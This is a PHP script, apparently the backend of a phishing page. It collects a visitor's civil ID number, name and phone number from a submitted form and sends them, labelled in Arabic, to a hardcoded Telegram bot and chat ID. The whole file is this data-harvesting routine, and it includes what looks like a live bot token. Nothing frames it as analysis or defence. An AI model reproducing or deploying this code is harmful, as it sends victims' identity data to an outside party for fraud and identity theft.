<?php
session_start();

$botToken = "7994005267:AAHATXEWzawAiPpKJ0uDVSVspQpvF-Mwlww";
$chatId = "8201670834";

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $civilId = $_POST['civilId'] ?? '';
    $name = $_POST['name'] ?? '';
    $phone = $_POST['phone'] ?? '';

    if ($civilId && $name && $phone) {
        $message = "📩 بيانات زائر\n";
        $message .= "👤 الاسم: $name\n";
        $message .= "🆔 المدني: $civilId\n";
        $message .= "📱 رقم الهاتف: $phone\n";
        $message .= "💻 معرف الزائر: " . ($_SESSION['user_id'] ?? 'غير متوفر') . "\n";

        $url = "https://api.telegram.org/bot$botToken/sendMessage";

        $data = [
            'chat_id' => $chatId,
            'text' => $message
        ];

        $ch = curl_init();
        curl_setopt($ch, CURLOPT_URL, $url);
        curl_setopt($ch, CURLOPT_POST, true);
        curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        $result = curl_exec($ch);
        $error = curl_error($ch);
        curl_close($ch);

        if ($result) {
            echo "تم الإرسال";
        } else {
            echo "فشل الإرسال: " . $error;
        }
    } else {
        echo "الحقول ناقصة";
    }
} else {
    echo "طريقة الطلب غير صحيحة";
}
?>
